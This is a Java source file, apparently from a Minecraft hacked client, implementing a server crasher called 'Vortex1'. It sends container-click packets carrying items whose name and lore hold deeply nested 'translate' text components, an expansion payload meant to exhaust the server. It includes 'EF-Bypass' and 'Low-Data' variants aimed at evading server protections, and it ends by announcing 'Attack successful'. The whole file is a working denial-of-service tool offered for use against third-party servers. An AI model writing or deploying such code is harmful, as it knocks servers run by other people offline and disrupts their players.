package us.whitedev.crashers.impl;

import de.florianmichael.vialoadingbase.ViaLoadingBase;
import it.unimi.dsi.fastutil.ints.Int2ObjectOpenHashMap;
import java.util.ArrayList;
import java.util.List;
import java.util.Locale;
import java.util.Optional;
import net.minecraft.nbt.CompoundTag;
import net.minecraft.nbt.ListTag;
import net.minecraft.nbt.StringTag;
import net.minecraft.network.protocol.game.ServerboundCommandSuggestionPacket;
import net.minecraft.network.protocol.game.ServerboundContainerClickPacket;
import net.minecraft.world.inventory.ClickType;
import net.minecraft.world.item.Items;
import us.whitedev.crashers.Crasher;
import us.whitedev.gui.clickgui.ClickGui;
import us.whitedev.helpers.BypassHelper;
import us.whitedev.helpers.PacketHelper;
import us.whitedev.protocol.XynisProtocol;
import us.whitedev.protocol.components.data.DataComponents;
import us.whitedev.protocol.components.data.impl.DataCustomName;
import us.whitedev.protocol.components.data.impl.DataLore;
import us.whitedev.protocol.components.objects.ItemStack;
import us.whitedev.protocol.packets.PacketCodec;
import us.whitedev.protocol.packets.play.PacketContainerClick;
import us.whitedev.utils.OptionType;
import us.whitedev.utils.OptionUtil;

public class Vortex1
implements Crasher {
    private static final String METHOD_NAME = "Vortex1";
    private boolean enabled = false;
    private final String translateString = "{\"translate\":\"%1$s\",\"with\":[{\"translate\":\"%1$s%1$s%1$s%1$s\",\"with\":[{\"translate\":\"%1$s%1$s%1$s%1$s\",\"with\":[{\"translate\":\"%1$s%1$s%1$s%1$s\",\"with\":[{\"translate\":\"%1$s%1$s%1$s%1$s\",\"with\":[{\"translate\":\"%1$s%1$s%1$s%1$s\",\"with\":[{\"translate\":\"%1$s%1$s%1$s%1$s\",\"with\":[{\"translate\":\"%1$s%1$s%1$s%1$s\",\"with\":[{\"translate\":\"%1$s%1$s%1$s%1$s\",\"with\":[{\"translate\":\"%1$s%1$s%1$s%1$s\",\"with\":[{\"translate\":\"%1$s%1$s%1$s%1$s\",\"with\":[{\"translate\":\"%1$s%1$s%1$s%1$s\",\"with\":[{\"translate\":\"%1$s%1$s%1$s%1$s\",\"with\":[\"..\"]}]}]}]}]}]}]}]}]}]}]}]}]}";

    @Override
    public void onMethod(String[] args) {
        int packets = Integer.parseInt(args[2]);
        int power = Integer.parseInt(args[3]);
        String type = args[4].toLowerCase(Locale.ROOT);
        this.setEnabled(true);
        msgHelper.sendMessage("Starting crashing with &f" + (ClickGui.IS_VISIBLE ? this.getName() : "******"), true);
        if (!type.equals("unreachable")) {
            int protocol = ViaLoadingBase.getInstance().getTargetVersion().getVersion();
            if (XynisProtocol.SUPPORTED_PROTOCOLS.contains(protocol)) {
                Int2ObjectOpenHashMap<ItemStack> itemMap = new Int2ObjectOpenHashMap<ItemStack>();
                ItemStack itemStack = new ItemStack(1, 1, this.getDataComponents(type, power));
                for (int i = 0; i < (type.equals("low-data") ? 1 : 10); ++i) {
                    itemMap.put(i, itemStack);
                }
                PacketCodec.sendPacket(new PacketContainerClick(protocol, 0, 1, 10, PacketContainerClick.ContainerActionType.CLICK_ITEM, PacketContainerClick.ContainerAction.RIGHT_CLICK, itemStack, itemMap), packets);
            } else {
                Int2ObjectOpenHashMap<net.minecraft.world.item.ItemStack> itemMap = new Int2ObjectOpenHashMap<net.minecraft.world.item.ItemStack>();
                net.minecraft.world.item.ItemStack itemStack = new net.minecraft.world.item.ItemStack(Items.CHERRY_CHEST_BOAT, 1, Optional.of(this.getNBTComponents(type, power)));
                for (int i = 0; i < (type.equals("low-data") ? 1 : 10); ++i) {
                    itemMap.put(i, itemStack);
                }
                PacketHelper.send(new ServerboundContainerClickPacket(0, 0, 1, 1, ClickType.PICKUP, itemStack, itemMap));
            }
        } else {
            PacketHelper.send(new ServerboundCommandSuggestionPacket(0, "xynis"));
        }
        this.setEnabled(false);
        msgHelper.sendMessage("Attack &asuccessful &7finished!", true);
    }

    private DataComponents getDataComponents(String type, int power) {
        String extra = bypassHelper.generateString(power, BypassHelper.StringType.BOOST2);
        String smallExtra = bypassHelper.generateString(1, BypassHelper.StringType.BOOST2);
        DataComponents components = new DataComponents();
        CompoundTag itemLoreText = bypassHelper.convert("{\"translate\":\"%1$s\",\"with\":[{\"translate\":\"%1$s%1$s%1$s%1$s\",\"with\":[{\"translate\":\"%1$s%1$s%1$s%1$s\",\"with\":[{\"translate\":\"%1$s%1$s%1$s%1$s\",\"with\":[{\"translate\":\"%1$s%1$s%1$s%1$s\",\"with\":[{\"translate\":\"%1$s%1$s%1$s%1$s\",\"with\":[{\"translate\":\"%1$s%1$s%1$s%1$s\",\"with\":[{\"translate\":\"%1$s%1$s%1$s%1$s\",\"with\":[{\"translate\":\"%1$s%1$s%1$s%1$s\",\"with\":[{\"translate\":\"%1$s%1$s%1$s%1$s\",\"with\":[{\"translate\":\"%1$s%1$s%1$s%1$s\",\"with\":[{\"translate\":\"%1$s%1$s%1$s%1$s\",\"with\":[{\"translate\":\"%1$s%1$s%1$s%1$s\",\"with\":[\"..\"]}]}]}]}]}]}]}]}]}]}]}]}]}");
        ArrayList<CompoundTag> itemLore = new ArrayList<CompoundTag>();
        switch (type) {
            case "default": 
            case "ef-bypass": {
                CompoundTag itemName = bypassHelper.convert(type.equals("ef-bypass") ? smallExtra : extra);
                for (int i = 0; i < 4; ++i) {
                    itemLore.add(itemLoreText);
                }
                DataCustomName dataCustomName = new DataCustomName(itemName);
                DataLore dataLore = new DataLore(itemLore);
                components.put(dataCustomName);
                components.put(dataLore);
                break;
            }
            case "low-data": {
                CompoundTag itemName = bypassHelper.convert(smallExtra);
                itemLore.add(itemLoreText);
                DataCustomName dataCustomName = new DataCustomName(itemName);
                DataLore dataLore = new DataLore(itemLore);
                components.put(dataCustomName);
                components.put(dataLore);
            }
        }
        return components;
    }

    private CompoundTag getNBTComponents(String type, int power) {
        String extra = bypassHelper.generateString(power, BypassHelper.StringType.BOOST2);
        String smallExtra = bypassHelper.generateString(1, BypassHelper.StringType.BOOST2);
        CompoundTag display = new CompoundTag();
        CompoundTag comp = new CompoundTag();
        ListTag lore = new ListTag();
        switch (type) {
            case "default": 
            case "ef-bypass": {
                StringTag loreLine = new StringTag("{\"translate\":\"%1$s\",\"with\":[{\"translate\":\"%1$s%1$s%1$s%1$s\",\"with\":[{\"translate\":\"%1$s%1$s%1$s%1$s\",\"with\":[{\"translate\":\"%1$s%1$s%1$s%1$s\",\"with\":[{\"translate\":\"%1$s%1$s%1$s%1$s\",\"with\":[{\"translate\":\"%1$s%1$s%1$s%1$s\",\"with\":[{\"translate\":\"%1$s%1$s%1$s%1$s\",\"with\":[{\"translate\":\"%1$s%1$s%1$s%1$s\",\"with\":[{\"translate\":\"%1$s%1$s%1$s%1$s\",\"with\":[{\"translate\":\"%1$s%1$s%1$s%1$s\",\"with\":[{\"translate\":\"%1$s%1$s%1$s%1$s\",\"with\":[{\"translate\":\"%1$s%1$s%1$s%1$s\",\"with\":[{\"translate\":\"%1$s%1$s%1$s%1$s\",\"with\":[\"..\"]}]}]}]}]}]}]}]}]}]}]}]}]}");
                for (int i = 0; i < 4; ++i) {
                    lore.add(loreLine);
                }
                display.put("Name", new StringTag(type.equals("ef-bypass") ? smallExtra : extra));
                display.put("Lore", lore);
                comp.put("display", display);
                break;
            }
            case "low-data": {
                lore.add(new StringTag("{\"translate\":\"%1$s\",\"with\":[{\"translate\":\"%1$s%1$s%1$s%1$s\",\"with\":[{\"translate\":\"%1$s%1$s%1$s%1$s\",\"with\":[{\"translate\":\"%1$s%1$s%1$s%1$s\",\"with\":[{\"translate\":\"%1$s%1$s%1$s%1$s\",\"with\":[{\"translate\":\"%1$s%1$s%1$s%1$s\",\"with\":[{\"translate\":\"%1$s%1$s%1$s%1$s\",\"with\":[{\"translate\":\"%1$s%1$s%1$s%1$s\",\"with\":[{\"translate\":\"%1$s%1$s%1$s%1$s\",\"with\":[{\"translate\":\"%1$s%1$s%1$s%1$s\",\"with\":[{\"translate\":\"%1$s%1$s%1$s%1$s\",\"with\":[{\"translate\":\"%1$s%1$s%1$s%1$s\",\"with\":[{\"translate\":\"%1$s%1$s%1$s%1$s\",\"with\":[\"..\"]}]}]}]}]}]}]}]}]}]}]}]}]}"));
                display.put("Name", new StringTag(smallExtra));
                display.put("Lore", lore);
                comp.put("display", display);
            }
        }
        return comp;
    }

    @Override
    public String getName() {
        return METHOD_NAME;
    }

    @Override
    public boolean getEnabled() {
        return this.enabled;
    }

    @Override
    public void setEnabled(boolean bool) {
        this.enabled = bool;
    }

    @Override
    public List<OptionUtil> getOptions() {
        return List.of(new OptionUtil("Packets", OptionType.INTEGER), new OptionUtil("Power", OptionType.INTEGER), new OptionUtil("Type", OptionType.LIST, new String[]{"Default", "EF-Bypass", "Low-Data", "Unreachable"}));
    }

    @Override
    public String getArgsUsage() {
        return "packets[100], power[10], type[default]";
    }

    @Override
    public String getDescription() {
        return "Low/Medium Data Server Crasher";
    }
}
